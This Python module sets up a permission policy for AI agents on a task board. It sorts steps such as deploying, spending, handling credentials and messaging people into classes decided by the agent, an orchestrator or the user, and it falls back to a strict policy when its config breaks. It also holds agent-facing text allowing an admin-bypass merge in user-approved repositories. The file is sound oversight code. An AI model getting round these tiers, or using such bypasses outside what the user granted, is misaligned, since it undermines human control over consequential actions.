"""Who decides what: every kind of step a thread can take belongs to an action class, and the user's policy says who
decides each class: the thread's agent itself, the orchestrator, or the user.

  thread         the agent does it without asking, and reports it
  orchestrator   the agent asks first; the orchestrator (the board's decision engine) answers, never the user
  user           only the user's own yes counts: a message of theirs that names the step, or their click on a card

The classes and the three presets are fixed here. The user's choice lives in policy.json (the preset, single classes
moved, limits, the names of their production systems, extra command patterns), read fresh every time.
Stdlib only and no board imports: the tool-call hook (policy_hook.py) loads this file on its own, for every shell
command an agent runs."""
import contextvars
import hashlib
import json
import os
import pathlib
import posixpath
import re
import shlex
import stat
import sys
import threading
import time
from collections.abc import Callable
from itertools import pairwise
from typing import Any, NamedTuple

# the board's own folder; the command hook runs this file from a copy (board/agents.py runtime) and names the folder
_PKG_DIR = pathlib.Path(__file__).resolve().parent
HERE = pathlib.Path(os.environ.get("BOARD_HOME") or _PKG_DIR.parent)
IS_PACKAGED_INSTALL = (
    not (HERE / "server.py").is_file()
    and not (HERE / ".git").exists()
    and ((HERE / "board" / "_assets").is_dir() or (_PKG_DIR / "_assets").is_dir())
)


def _default_user_config_base() -> pathlib.Path:
    if not IS_PACKAGED_INSTALL:
        data_dir = (os.environ.get("BOARD_DATA_DIR") or "").strip()     # a container's volume (see board/__init__.py)
        return pathlib.Path(data_dir) if data_dir else HERE
    explicit_data = (os.environ.get("BOARD_DATA") or "").strip()
    if explicit_data:
        return pathlib.Path(explicit_data)
    if sys.platform == "win32":
        base = pathlib.Path(os.environ.get("LOCALAPPDATA") or pathlib.Path.home() / "AppData" / "Local")
        return base / "board"
    base = pathlib.Path(os.environ.get("XDG_DATA_HOME") or pathlib.Path.home() / ".local" / "share")
    return base / "board"


_USER_CONFIG_BASE = _default_user_config_base()
POLICY_FILE = _USER_CONFIG_BASE / "policy.json"     # the user's own (stays out of git)
_REPO_EXAMPLE = HERE / "policy.example.json"
EXAMPLE_FILE = _REPO_EXAMPLE if _REPO_EXAMPLE.exists() else (_PKG_DIR / "_assets" / "policy.example.json")  # shipped; copied on first start
FORCED: dict[str, Any] | None = None                # tests set this instead of a file


def provider_cli() -> str:
    """The VPS provider's CLI. Its name is written only in the adapter file in deploy/vps, which the command check's
    runtime copy holds next to this file. Without a name this file does not load: the command check then asks instead of
    letting provider commands through unchecked."""
    for folder in (_PKG_DIR.parent / "deploy" / "vps", _PKG_DIR / "_assets" / "deploy" / "vps"):
        if not folder.is_dir():
            continue
        for path in sorted(folder.glob("*.py")):
            found = re.search(r'^CLI = "([\w.-]+)"', path.read_text(encoding="utf-8"), re.M)
            if found:
                return found.group(1)
    raise RuntimeError("no provider CLI named: the adapter file in deploy/vps is missing")


PROVIDER_CLI = provider_cli()
_PC = re.escape(PROVIDER_CLI)

TIERS = ("thread", "orchestrator", "user")
PRESETS = ("hands-off", "balanced", "strict")
PRESET_ABOUT = {
    "hands-off": "You are asked only about production, publishing, real people, big spending, destroying data, your "
                 "machine's setup and things only you have. The orchestrator decides everything else.",
    "balanced": "Also yours: merging and pushing to the main branch, new servers, any spending, sending data to other "
                "services, new keys, product choices. The orchestrator decides the routine.",
    "strict": "Everything that leaves this PC or touches money, keys or live systems is yours.",
}
DEFAULT_PRESET = "balanced"
T, O, U = TIERS  # noqa: E741


class Cls(NamedTuple):
    id: str
    group: str
    title: str                       # a few plain words, for the page
    what: str                        # one line, for the page and the prompts
    tiers: tuple[str, str, str]      # who decides in hands-off, balanced, strict
    fixed: bool = False              # can't be moved (it would make no sense, or it is a safety setting)
    allow: bool = False              # when permitted, the board lets a matching command through by itself


CLASSES: tuple[Cls, ...] = (
    Cls("local-work", "the work itself", "work in its own folder",
        "reading, changing, building and testing in the thread's own folder; local commits", (T, T, T), fixed=True),
    Cls("sandbox", "the work itself", "its own test containers",
        "test containers, networks, volumes and throwaway databases of its own: labelled, limited, removed afterwards",
        (T, T, T)),
    Cls("own-cleanup", "the work itself", "cleaning up after itself",
        "removing what the thread itself created: temporary files, its own branches, containers and scratch folders",
        (T, T, T)),
    Cls("technical-choice", "the work itself", "technical choices",
        "choosing between technical options that can be undone; small defaults like names, ports and file locations",
        (T, T, T)),
    Cls("dependencies", "the work itself", "adding a library",
        "adding a library to the project's own dependency list", (T, T, O)),
    Cls("install-software", "the work itself", "installing a program on this PC",
        "installing a program or a global tool on this PC (winget, npm -g, pipx and the like)", (O, O, U)),
    Cls("optional-extra", "the work itself", "optional extras",
        "an extra beyond the goal that the thread itself calls optional", (O, O, O)),
    Cls("review", "the work itself", "independent reviews",
        "running an independent review, and fixing what it finds inside the goal", (O, O, O)),
    Cls("flagged-step", "the work itself", "steps the agent's own safety check stops",
        "a command or a file outside its folder that the agent's own safety check stopped and no other line here names",
        (O, U, U)),

    Cls("push-feature", "code hosting", "pushing its own branch",
        "pushing commits to the thread's own feature branch; opening or updating its pull request", (T, T, T)),
    Cls("push-default", "code hosting", "pushing to the main branch",
        "pushing commits straight to the main branch (main, master) or a release branch", (O, U, U)),
    Cls("merge-pr", "code hosting", "merging a pull request",
        "merging a pull request into the main branch", (O, U, U), allow=True),
    Cls("new-repo", "code hosting", "creating a repository",
        "creating a private repository, fork or package under your organisation", (O, O, U), allow=True),
    Cls("rewrite-history", "code hosting", "rewriting shared history",
        "force-pushing or rewriting a branch others use (main, staging, release); deleting branches or tags the "
        "thread did not create", (U, U, U)),
    Cls("skip-checks", "code hosting", "skipping a safety check",
        "skipping a safety check: --no-verify, an admin merge past required checks, switching a check or a "
        "protection off", (U, U, U)),

    Cls("deploy-test", "releasing", "deploying to a test environment",
        "deploying to staging, test, preview or development; pushing or merging into a staging branch", (O, O, U),
        allow=True),
    Cls("production", "releasing", "changing production",
        "anything that changes production or a live system real users depend on: deploying, migrating, restarting, "
        "changing its settings or data; pushing or merging into a production branch", (U, U, U)),
    Cls("production-read", "releasing", "reading from production",
        "reading from production: logs, status, read-only queries", (O, U, U)),
    Cls("publish", "releasing", "publishing for the public",
        "publishing a package, image, release or content where others can get it", (U, U, U)),

    Cls("provision", "servers and money", "new servers and cloud resources",
        "creating or changing servers and cloud resources that are not production: a new VPS, a test database, a "
        "test DNS name", (O, U, U), allow=True),
    Cls("remote-server", "servers and money", "working on a server that is not production",
        "running commands on, or copying files to, a remote machine that is not production (a test server, a new VPS)",
        (T, O, U)),
    Cls("spend-small", "servers and money", "spending within your limit",
        "spending money up to {step} per step and {thread} per thread: a small server, model calls, a paid test run",
        (O, U, U)),
    Cls("spend-big", "servers and money", "spending above your limit",
        "spending more than {step} per step or {thread} per thread; a new subscription or contract", (U, U, U)),

    Cls("external-ai", "outside services", "sending project data to AI services",
        "sending this project's files and data to AI model services (OpenAI, Anthropic, Google and the like) with keys "
        "that are already on this PC", (T, O, U), allow=True),
    Cls("external-send", "outside services", "sending project data elsewhere",
        "sending this project's data to another outside service: an upload, a webhook, a form", (O, U, U)),

    Cls("use-credentials", "keys and access", "using keys and sign-ins that exist",
        "using sign-ins and keys that already exist on this PC, for the service they belong to", (T, T, U)),
    Cls("create-credentials", "keys and access", "creating keys and sign-ins",
        "creating a new key, token or sign-in for the thread's own resources and storing it where it belongs, never "
        "printed", (O, U, U)),
    Cls("change-credentials", "keys and access", "changing or reading out credentials",
        "changing, rotating, revoking or reading out existing credentials and sign-ins", (U, U, U)),
    Cls("machine-setup", "keys and access", "changing this PC's setup",
        "changing this PC's own setup{protected}: system or security settings, sudo, scheduled tasks; physical actions "
        "(power, cables, networks)", (U, U, U)),

    Cls("real-people", "people and data", "email and messages to real people",
        "email or messages to customers or anyone outside your team; posting in public under your name", (U, U, U)),
    Cls("delete-data", "people and data", "deleting data it did not create",
        "deleting or overwriting data the thread did not create: databases, backups, repositories, cloud resources, "
        "other people's branches", (U, U, U)),

    Cls("product-choice", "direction", "product and business choices",
        "a business or product choice inside the goal: wording, naming, which variant, what a default should be",
        (O, U, U)),
    Cls("goal-change", "direction", "changing the goal",
        "changing the thread's goal, or dropping a part the task requires", (U, U, U)),
    Cls("only-you", "direction", "things only you have",
        "something only you have or can do: a fact only you know, a password or code only you hold, a click in your "
        "own account, a physical action", (U, U, U), fixed=True),

    Cls("start-thread", "the board", "starting a proposed thread",
        "starting a new thread the orchestrator proposes", (O, U, U)),
    Cls("close-thread", "the board", "closing a finished thread",
        "moving a thread whose goal is reached to done", (U, U, U)),
    Cls("thread-settings", "the board", "a thread's permissions",
        "changing a thread's permission mode or allowed tools", (U, U, U), fixed=True),
)
BY_ID = {c.id: c for c in CLASSES}
# "gh-run-watch" (unbounded_watch) is deliberately not here: BY_ID is the list of the policy's classes, each with a tier
# per preset, a line on the policy page and in the agents' rules. A refusal the board makes by itself, whatever the
# tiers say, is none of them; its id only labels the refusal (Verdict.classes, permissions.route "by").
LIMITS = {                        # per preset: hands-off, balanced, strict
    "spend_per_step": (25, 25, 25),            # money, in your own currency: up to this per step is "spend-small"
    "spend_per_thread": (100, 100, 100),       # and up to this per thread
    "continues_without_you": (10, 10, 5),      # steps the orchestrator sends a thread in a row before it rests a while
    "decisions_per_hour": (40, 20, 12),        # orchestrator decisions per thread per hour
    "agent_cost_per_hour": (40, 40, 40),       # USD of agent runs per thread per hour; over it the thread rests
}
LIMIT_ABOUT = {
    "spend_per_step": "money one step may cost and still count as spending within your limit",
    "spend_per_thread": "money one thread may cost in total and still count as within your limit",
    "continues_without_you": "steps in a row the orchestrator gives a thread before it rests a while (the board goes on by itself)",
    "decisions_per_hour": "orchestrator decisions per thread per hour; above it the thread rests until the hour frees up",
    "agent_cost_per_hour": "US dollars of agent runs per thread per hour; above it the thread rests until it is under again",
}
LISTS = {
    # what counts as production in a command or a sentence, besides the words production and prod
    "production_names": [],
    # GitHub owners (organisations, accounts) that are the user's own: an issue opened in a repository of anyone else
    # is a message to real people
    "own_orgs": [],
    # hosts an agent may send project data to as part of normal work (reads and writes are not "sending data elsewhere")
    "trusted_hosts": ["github.com", "api.github.com", "uploads.github.com", "raw.githubusercontent.com",
                      "objects.githubusercontent.com", "codeload.github.com", "ghcr.io", "registry.npmjs.org", "pypi.org",
                      "files.pythonhosted.org", "crates.io", "proxy.golang.org", "nuget.org", "api.nuget.org"],
    # AI model services (class external-ai)
    "ai_hosts": ["api.openai.com", "api.anthropic.com", "generativelanguage.googleapis.com", "aiplatform.googleapis.com",
                 "openai.azure.com", "api.mistral.ai", "api.groq.com", "openrouter.ai", "api.x.ai", "api.cohere.com",
                 "api.deepseek.com", "api.together.xyz", "api.perplexity.ai", "api.fireworks.ai", "api.replicate.com"],
}

_cache: dict[str, Any] = {}
_cache_lock = threading.Lock()


def policy_file() -> pathlib.Path:
    """The user's policy file: policy.json in the board's folder, or the file env BOARD_POLICY names (a second board,
    started for a test, keeps its own)."""
    p = os.environ.get("BOARD_POLICY") or ""
    return pathlib.Path(p) if p and p not in PRESETS else POLICY_FILE


def load() -> dict[str, Any]:
    """Publish only validated file changes. A fresh command hook may have no previous snapshot. The file is read and
    parsed outside _cache_lock (a slow disk or a FIFO in its place must not stall every other lookup), only a regular
    file is read, and the cached snapshot is swapped under the lock."""
    if FORCED is not None:
        return _validated(FORCED, [])
    preset = os.environ.get("BOARD_POLICY")
    if preset in PRESETS:
        return _build({"preset": preset}, [])
    path = policy_file().absolute()
    with _cache_lock:
        if _cache.get("path") != path:
            _cache.clear()
            _cache["path"] = path
        previous = _cache.get("valid")
        seen = bool(_cache.get("seen"))
        gen = _cache.get("gen", 0)
        cached_key, cached = _cache.get("key"), _cache.get("built")
        cached_text = _cache.get("text")
    text = ""
    source = path
    try:
        try:
            st = path.stat()
        except FileNotFoundError:
            if seen or path.is_symlink():
                raise
            source = EXAMPLE_FILE
            try:
                st = source.stat()
            except FileNotFoundError:
                return _build({}, [])
        else:
            seen = True
        key = (source, st.st_ino, st.st_mtime_ns, st.st_ctime_ns, st.st_size)
        if cached_key == key and cached is not None and sys.platform != "win32":
            return cached
        text = _read_regular(source)
        if cached_key == key and cached is not None and text == cached_text:
            # Windows has no change time to look at (st_ctime is the creation time there), so a rewrite of the same
            # size with the old modified time put back can only be told by the content
            return cached
        raw = json.loads(text)
    except (OSError, ValueError, RecursionError) as e:
        if seen:
            with _cache_lock:
                if _cache.get("path") == path:
                    _cache["seen"] = True
                    _cache["gen"] = _cache.get("gen", 0) + 1     # a failed read is newer than what was read before it
        return _validated({}, [f"policy.json can't be read ({type(e).__name__})"], previous, text)
    pol = _validated(raw, [], previous)
    with _cache_lock:
        # publish only when nothing was published since this read began: a slower read of an older file, finishing
        # after a newer one, must not put the older snapshot back (the generation says which came first)
        if _cache.get("path") == path and _cache.get("gen", 0) == gen:
            if seen:
                _cache["seen"] = True
            if not pol["problems"]:
                _cache["valid"] = pol
            _cache.update(key=key, built=pol, text=text, gen=gen + 1)
    return pol


POLICY_READ_LIMIT = 4 << 20       # a policy file is a few kilobytes: more than this is not one


def _read_regular(path: pathlib.Path) -> str:
    """The text of a regular file. A FIFO, a device or a folder is refused without blocking: the file is opened
    non-blocking and checked by its open handle, so a swap after a stat can't slip a FIFO in."""
    flags = os.O_RDONLY | getattr(os, "O_NONBLOCK", 0) | getattr(os, "O_NOCTTY", 0) | getattr(os, "O_BINARY", 0)
    if not stat.S_ISREG(os.stat(path).st_mode):
        raise OSError(f"{path.name} is not a regular file")
    fd = os.open(path, flags)
    try:
        if not stat.S_ISREG(os.fstat(fd).st_mode):
            raise OSError(f"{path.name} is not a regular file")
        chunks: list[bytes] = []
        size = 0
        while chunk := os.read(fd, 65536):
            chunks.append(chunk)
            size += len(chunk)
            if size > POLICY_READ_LIMIT:
                raise OSError(f"{path.name} is too large to be a policy file")
    finally:
        os.close(fd)
    return b"".join(chunks).decode("utf-8")


_NT_KEY = re.compile(r'"never_touch"\s*:\s*\[')
_NT_GLOB = re.compile(r'"glob"\s*:\s*("(?:[^"\\]|\\.)*")')


def never_salvage(text: str) -> list[dict[str, Any]]:
    """The never-touch rules still legible in a policy file that does not parse as a whole (cut off, a stray comma
    elsewhere): the board fails closed, and the user's own paths stay protected. Each rule kept is written out in
    full, or at least its glob; the rest of the file is not trusted."""
    m = _NT_KEY.search(text or "")
    if not m:
        return []
    dec = json.JSONDecoder()
    items: list[Any] = []
    i = m.end()
    while i < len(text):
        while i < len(text) and text[i] in " \t\r\n,":
            i += 1
        if i >= len(text) or text[i] == "]":
            break
        try:
            item, i = dec.raw_decode(text, i)
        except (ValueError, RecursionError):
            # cut off inside a rule: its glob, and any glob after it, if they can still be read
            for g in _NT_GLOB.finditer(text, i):
                try:
                    items.append(json.loads(g.group(1)))
                except ValueError:
                    pass
            break
        items.append(item)
    rules: list[dict[str, Any]] = []
    for item in items:
        if isinstance(item, dict):
            item = {k: item[k] for k in ("glob", "read") if k in item}     # examples are not checked here
        rules.extend(never_parse([item])[0])
    return rules


def _validated(raw: Any, problems: list[str], previous: dict[str, Any] | None = None, text: str = "") -> dict[str, Any]:
    if not isinstance(raw, dict):
        problems.append("policy.json is not a JSON object")
        raw = {}
    pol = _build(raw, problems)
    if not problems:
        return pol
    if previous is not None:
        return {**previous, "problems": [*problems, "Keeping the last valid policy."]}
    # Strict alone still delegates some steps. Suppress exceptions and guard even unclassified
    # commands because a missing custom pattern could have protected them.
    closed = _build({"preset": "strict"}, problems)
    closed["tiers"] = {c.id: U if not c.fixed else c.tiers[-1] for c in CLASSES}
    closed["moved"] = {c.id: U for c in CLASSES if not c.fixed and c.tiers[-1] != U}
    closed["suspended"] = True
    # the user's never-touch rules hold while the policy is broken: those of the parsed file, or, when it does not
    # parse, the ones still legible in its text (file_verdict refuses every write meanwhile)
    closed["never_touch"] = pol["never_touch"] or never_salvage(text)
    closed["repo_rules"] = pol["repo_rules"]  # still visible for repair
    return closed


def _obj(v: Any) -> dict[str, Any]:
    return v if isinstance(v, dict) else {}


def _build(raw: dict[str, Any], problems: list[str]) -> dict[str, Any]:
    """Parse all fields so the settings page can report every problem in one pass."""
    preset = raw.get("preset", DEFAULT_PRESET)
    if preset not in PRESETS:
        problems.append(f"unknown preset {preset!r}")
        preset = "strict"
    for field in ("classes", "limits", "commands"):
        if field in raw and not isinstance(raw[field], dict):
            problems.append(f"{field} must be an object")
    if "protected_setup" in raw and not isinstance(raw["protected_setup"], str):
        problems.append("protected_setup must be text")
    i = PRESETS.index(preset)
    tiers = {c.id: c.tiers[i] for c in CLASSES}
    for cid, tier in _obj(raw.get("classes")).items():
        c = BY_ID.get(str(cid))
        if not c or tier not in TIERS:
            problems.append(f"classes: {cid!r}: {tier!r} is not a known class and one of {', '.join(TIERS)}")
        elif c.fixed and tier != c.tiers[i]:
            problems.append(f"classes: {cid} can't be moved")
        else:
            tiers[c.id] = tier
    limits: dict[str, float] = {k: v[i] for k, v in LIMITS.items()}
    for k, v in _obj(raw.get("limits")).items():
        if k in limits and isinstance(v, (int, float)) and not isinstance(v, bool) and 0 <= v < float("inf"):
            limits[k] = v
        else:
            problems.append(f"limits: {k!r} must be one of {', '.join(LIMITS)} and a number")
    lists = {}
    name_deciders, why = _name_deciders(raw.get("production_names"))
    problems.extend(why)
    for k, default in LISTS.items():
        v = raw.get(k)
        if k == "production_names" and isinstance(v, list):
            v = [x.get("name") if isinstance(x, dict) else x for x in v]
        extra = [str(x).strip() for x in v if isinstance(x, str) and x.strip()] if isinstance(v, list) else []
        if k in raw and (not isinstance(v, list) or not all(isinstance(x, str) for x in v)):
            problems.append(f"{k} must be a list of names")
        lists[k] = [*default, *[x for x in extra if x not in default]]
    commands: dict[str, list[re.Pattern[str]]] = {}
    for cid, pats in _obj(raw.get("commands")).items():
        if cid not in BY_ID or not isinstance(pats, list):
            problems.append(f"commands: {cid!r} must be a known class with a list of patterns")
            continue
        for p in pats:
            if not isinstance(p, str):
                problems.append(f"commands: {cid}: patterns must be strings")
                continue
            try:
                commands.setdefault(cid, []).append(re.compile(p, re.I))
            except (re.error, OverflowError, RecursionError) as e:
                problems.append(f"commands: {cid}: pattern {p!r} is not valid ({e})")
    repo_rules, why = _repo_rules(raw.get("repo_rules"))
    problems.extend(why)
    never, why = never_parse(raw.get("never_touch"))
    problems.extend(why)
    protected = raw.get("protected_setup")
    pol = {"preset": preset, "tiers": tiers, "limits": limits, **lists, "name_deciders": name_deciders,
           "commands": commands, "repo_rules": repo_rules,
           "never_touch": never,
           "protected_setup": " ".join(protected.split()) if isinstance(protected, str) else "",
           "moved": {k: v for k, v in tiers.items() if v != BY_ID[k].tiers[i]}, "problems": problems}
    return pol


NAME_DECIDERS = (O, U)        # who may decide the production steps of one name of its own


def _name_deciders(v: Any) -> tuple[dict[str, str], list[str]]:
    """production_names entries that carry their own decider ({"name": "invoice processor", "decider":
    "orchestrator"}): the steps on that system are decided by it, while plain names keep the class's decider. One
    system can be opened that way without opening the others. name (casefolded, spaces as one) -> tier."""
    out: dict[str, str] = {}
    problems: list[str] = []
    for x in v if isinstance(v, list) else []:
        if not isinstance(x, dict):
            continue
        name = " ".join(str(x.get("name") or "").split())
        decider = x.get("decider")
        if not name:
            problems.append(f"production_names: {x!r} needs a name")
        elif decider not in NAME_DECIDERS:
            problems.append(f"production_names: {name!r}: decider {decider!r} must be one of {', '.join(NAME_DECIDERS)}")
        else:
            out[name.casefold()] = decider
    return out, problems


def name_tier(cid: str, text: str, pol: dict[str, Any]) -> str:
    """Who decides a production step whose words are text: the decider of the production names it names when every
    one of them carries its own (the strictest of them), else the class's own. A step that also says production,
    prod or prd in its own words, or names none of the names, keeps the class's decider."""
    base = pol["tiers"].get(cid, U)
    deciders = pol.get("name_deciders") or {}
    if cid not in ("production", "production-read") or not deciders or re.search(r"(?i)" + PROD, text or ""):
        return base
    named = prod_names_in(text, pol)
    if not named or any(n.casefold() not in deciders for n in named):
        return base
    order = {T: 0, O: 1, U: 2}
    return max((deciders[n.casefold()] for n in named), key=lambda tr: order.get(tr, 2))


def tier(cid: str, pol: dict[str, Any] | None = None) -> str:
    """Who decides this class. A class nobody knows is the user's."""
    return (pol or load())["tiers"].get(cid, U)


def limit(name: str) -> float:
    return float(load()["limits"][name])


def what(c: Cls, pol: dict[str, Any] | None = None) -> str:
    pol = pol or load()
    lim = pol["limits"]
    prot = f" ({pol['protected_setup']})" if pol.get("protected_setup") else ""
    return c.what.format(step=f"{lim['spend_per_step']:g}", thread=f"{lim['spend_per_thread']:g}", protected=prot)


def signature() -> str:
    """A short mark of the policy in force: it changes when a tier, a limit or a name list changes."""
    pol = load()
    rules = [[r["repo"], r["allow"]] for r in pol.get("repo_rules") or []]
    never = [[r["glob"], r["read"]] for r in pol.get("never_touch") or []]
    text = json.dumps([pol["tiers"], pol["limits"], pol["production_names"], *([rules] if rules else []),
                       *([never] if never else [])], sort_keys=True)
    return hashlib.sha256(text.encode()).hexdigest()[:10]


def known(ids: Any) -> list[str]:
    """The class ids in a list or a comma-separated line that exist, in the order given, each once."""
    raw = ids if isinstance(ids, (list, tuple)) else re.split(r"[,;\s]+", str(ids or ""))
    out: list[str] = []
    for x in raw:
        cid = str(x).strip().strip("`'\"*.<>[]()").lower()
        if cid in BY_ID and cid not in out:
            out.append(cid)
    return out


def describe() -> dict[str, Any]:
    """Everything the page's "who decides" panel shows."""
    pol = load()
    i = PRESETS.index(pol["preset"])
    groups: list[dict[str, Any]] = []
    for c in CLASSES:
        if not groups or groups[-1]["name"] != c.group:
            groups.append({"name": c.group, "classes": []})
        groups[-1]["classes"].append({"id": c.id, "title": c.title, "what": what(c, pol), "tier": pol["tiers"][c.id],
                                      "preset_tier": c.tiers[i], "fixed": c.fixed})
    return {"preset": pol["preset"], "presets": [{"id": p, "about": PRESET_ABOUT[p],
                                                   "tiers": {c.id: c.tiers[PRESETS.index(p)] for c in CLASSES}}
                                                  for p in PRESETS],
            "groups": groups, "limits": pol["limits"], "preset_limits": {k: v[i] for k, v in LIMITS.items()},
            "limit_about": LIMIT_ABOUT, "tiers": list(TIERS),
            "production_names": pol["production_names"][len(LISTS["production_names"]):],
            "repo_rules": pol["repo_rules"], "never_touch": pol["never_touch"],
            "repo_steps": [{"id": k, "title": v["title"], "what": v["what"]} for k, v in REPO_STEPS.items()],
            "problems": pol["problems"], "signature": signature()}


def _example() -> dict[str, Any]:
    """What the shipped example holds: the policy in force while the user has no file of their own."""
    try:
        raw = json.loads(EXAMPLE_FILE.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}
    if not isinstance(raw, dict):
        return {}
    if raw.get("preset") not in PRESETS:
        raw.pop("preset", None)                      # load() read it as the default preset
    return raw


def save(change: dict[str, Any]) -> str:
    """Write the user's choice from the page into policy.json: the preset, classes moved away from it, limits that
    differ from it, their production names. Everything else in the file stays; while there is no file yet, the first
    save starts from the shipped example, which was in force until then. A file that is there but can't be read is
    never written over. Returns '' or why not."""
    if not isinstance(change, dict):
        return "nothing to save"
    raw, why = _own_file()
    if why:
        return why
    preset = change.get("preset", raw.get("preset") or DEFAULT_PRESET)
    if preset not in PRESETS:
        return "preset must be one of " + ", ".join(PRESETS)
    i = PRESETS.index(preset)
    if "classes" in change:
        if not isinstance(change["classes"], dict):
            return "classes must be an object"
        moved = {}
        for cid, t in change["classes"].items():
            c = BY_ID.get(cid)
            if not c or t not in TIERS:
                return f"unknown class or tier: {cid}: {t}"
            if c.fixed and t != c.tiers[i]:
                return f"{c.title} can't be moved"
            if t != c.tiers[i]:
                moved[cid] = t
        raw["classes"] = moved
    elif change.get("preset") and change["preset"] != raw.get("preset"):
        raw["classes"] = {}                          # a new preset starts clean
    if "limits" in change:
        if not isinstance(change["limits"], dict):
            return "limits must be an object"
        lim = {}
        for k, v in change["limits"].items():
            if k not in LIMITS or isinstance(v, bool) or not isinstance(v, (int, float)) or v < 0:
                return f"limit {k} must be a number, zero or more"
            if v != LIMITS[k][i]:
                lim[k] = v
        raw["limits"] = lim
    if "production_names" in change:
        names = change["production_names"]
        if not isinstance(names, list) or not all(isinstance(x, str) for x in names):
            return "production names must be a list of words"
        kept: dict[str, str] = {}                    # each name once, whatever its case: the first spelling stays
        for x in names:
            name = " ".join(x.split())
            if name:
                kept.setdefault(name.casefold(), name)
        # a name that carries its own decider in the file keeps it (the page lists names only)
        own, _ = _name_deciders(raw.get("production_names"))
        raw["production_names"] = [{"name": n, "decider": own[k]} if k in own else n for k, n in kept.items()][:50]
    if "never_touch" in change:
        listed = change["never_touch"]
        if not isinstance(listed, list) or len(listed) > 50:
            return "never_touch must be a list of at most 50 rules"
        ok_rules, bad = never_parse(listed)
        if bad or len(ok_rules) != len(listed):
            return (bad or ["a rule could not be read"])[0]
        for r in ok_rules:
            if not r["match"] or not r["not_match"]:
                return f"the rule {r['glob']} needs an example path it covers and one it doesn't"
        raw["never_touch"] = [{"glob": r["glob"], **({"read": True} if r["read"] else {}),
                               "match": r["match"], "not_match": r["not_match"]} for r in ok_rules]
    raw["preset"] = preset
    return _write_file(raw)


def _own_file() -> tuple[dict[str, Any], str]:
    """The user's policy file as written, to change it ('' or why it can't be changed). While there is no file yet,
    the shipped example, which was in force until then."""
    if FORCED is not None or os.environ.get("BOARD_POLICY") in PRESETS:
        return {}, "this board's policy is fixed for a test: it can't be changed here"
    target = policy_file()
    unsaved = f": nothing was saved. Fix {target.name} or remove it, then save again."
    if not target.exists():
        raw = _example()                             # the first save starts from what was in force until now
        raw.pop("_about", None)                      # the example's note is about the example: the user's file gets its own
        return raw, ""
    # the user's file is never written over when it can't be read: what it holds would be lost
    try:
        raw = json.loads(target.read_text(encoding="utf-8"))
    except json.JSONDecodeError as e:
        return {}, f"{target.name} can't be read: it has an error at line {e.lineno} ({e.msg})" + unsaved
    except (OSError, ValueError) as e:
        return {}, f"{target.name} can't be read ({type(e).__name__})" + unsaved
    if not isinstance(raw, dict):
        return {}, f"{target.name} can't be read: it is not a JSON object" + unsaved
    return raw, ""


def _write_file(raw: dict[str, Any]) -> str:
    """Write the user's policy file in one step: '' or why not."""
    target = policy_file()
    raw.setdefault("_about", "Who decides what on the board. Edit it here or in the board's settings menu (who decides). "
                             "The board reads it fresh every time. See README.md, 'Who decides what'.")
    tmp = target.with_suffix(".json.tmp")
    try:
        target.parent.mkdir(parents=True, exist_ok=True)
        tmp.write_text(json.dumps(raw, indent=1) + "\n", encoding="utf-8")
        tmp.replace(target)
    except OSError as e:
        try:
            tmp.unlink(missing_ok=True)
        except OSError:
            pass
        return f"{target.name} could not be written ({e.strerror or type(e).__name__}): nothing was saved"
    with _cache_lock:
        _cache.clear()
    return ""


# ---- Repository rules -------------------------------------------------------------------------------------------
# The user's own exceptions for single repositories (policy.json, "repo_rules"): in that repository, and nowhere else,
# the agents may take a step the classes above keep for someone else. Added, changed and removed in the "who decides"
# panel, or by the orchestrator for the user (POST /api/policy/repo-rules); every rule says who added it and when.
# Each kind of step is narrow on purpose: the command check lets exactly that command through, nothing like it.
REPO_STEPS: dict[str, dict[str, Any]] = {
    "admin-merge": {
        "title": "merging green pull requests with the admin bypass",
        "what": "merging a pull request whose checks are all green with the admin bypass past the required review, "
                "as a merge commit",
        "agent": "you may merge a pull request whose checks are all green with the admin bypass past the required "
                 "code-owner review, using a merge commit pinned to the head commit whose checks went green: "
                 "`gh pr merge <number> --admin --merge --match-head-commit <full head sha>` (a cd in front is fine, "
                 "nothing else chained to it or set before it; add `-R owner/name` of this repository when the "
                 "folder has another remote too), without asking. Wait for the checks first and take the sha from "
                 "`gh pr view <number> --json headRefOid`; a red or pending check, or a newer head, still needs the user. "
                 "The head must contain the current main, or at least be apart from it: when main moved on and "
                 "changed a file your pull request changes (the board refuses the merge and says so), merge main into "
                 "your branch, push, wait for green on the new head, then merge. When main is red, "
                 "the head must contain main and pass its own checks. "
                 "The board refuses a merge of a head that is not green",
        "classes": ("merge-pr", "skip-checks"),
    },
}
REPO_NAME = re.compile(r"^[A-Za-z0-9][\w.-]{0,99}/[A-Za-z0-9_.][\w.-]{0,99}$")
REPO_RULES_MAX = 50
NOTE_MAX = 300


def _rule_id(r: dict[str, Any]) -> str:
    """A rule's id: the one it was saved with, or, for a rule written into the file by hand, one made from its
    repository (the same here and when it is changed or removed, so a hand-written rule can be edited too)."""
    rid = r.get("id")
    if isinstance(rid, (str, int)) and not isinstance(rid, bool) and str(rid).strip():
        return str(rid).strip()[:40]
    repo = r.get("repo")
    return hashlib.sha256((repo.strip().lower() if isinstance(repo, str) else "").encode()).hexdigest()[:8]


def _text(v: Any, most: int) -> str:
    return " ".join(v.split())[:most] if isinstance(v, str) else ""


def _repo_rule(r: Any) -> tuple[dict[str, Any] | None, list[str]]:
    """One rule as written in the file: (the rule, or None when it cannot hold, and what is wrong with it)."""
    written = r.get("repo") if isinstance(r, dict) else None
    repo = written.strip() if isinstance(written, str) else ""
    listed = r.get("allow") if isinstance(r, dict) else None
    listed = listed if isinstance(listed, list) else []
    allow = [a for a in listed if isinstance(a, str) and a in REPO_STEPS]
    if not REPO_NAME.match(repo) or not allow:
        shown = repo or (json.dumps(r, default=str)[:120] if r is not None else "null")
        return None, [f"repo_rules: {shown} left out: it needs a repository (owner/name) and one of: {', '.join(REPO_STEPS)}"]
    unknown = [a for a in listed if not (isinstance(a, str) and a in REPO_STEPS)]
    why = [f"repo_rules: {repo}: unknown steps left out: {', '.join(json.dumps(a, default=str)[:40] for a in unknown)}"] if unknown else []
    rule = {"id": _rule_id(r), "repo": repo, "allow": list(dict.fromkeys(allow)), "note": _text(r.get("note"), NOTE_MAX),
            "added_by": _text(r.get("added_by"), 80), "added_at": _text(r.get("added_at"), 40)}
    if _text(r.get("words"), NOTE_MAX):
        rule["words"] = _text(r.get("words"), NOTE_MAX)
    if _text(r.get("changed_by"), 80):
        rule.update(changed_by=_text(r.get("changed_by"), 80), changed_at=_text(r.get("changed_at"), 40))
    return rule, why


def _in_force(v: Any) -> tuple[list[tuple[int, dict[str, Any]]], list[str]]:
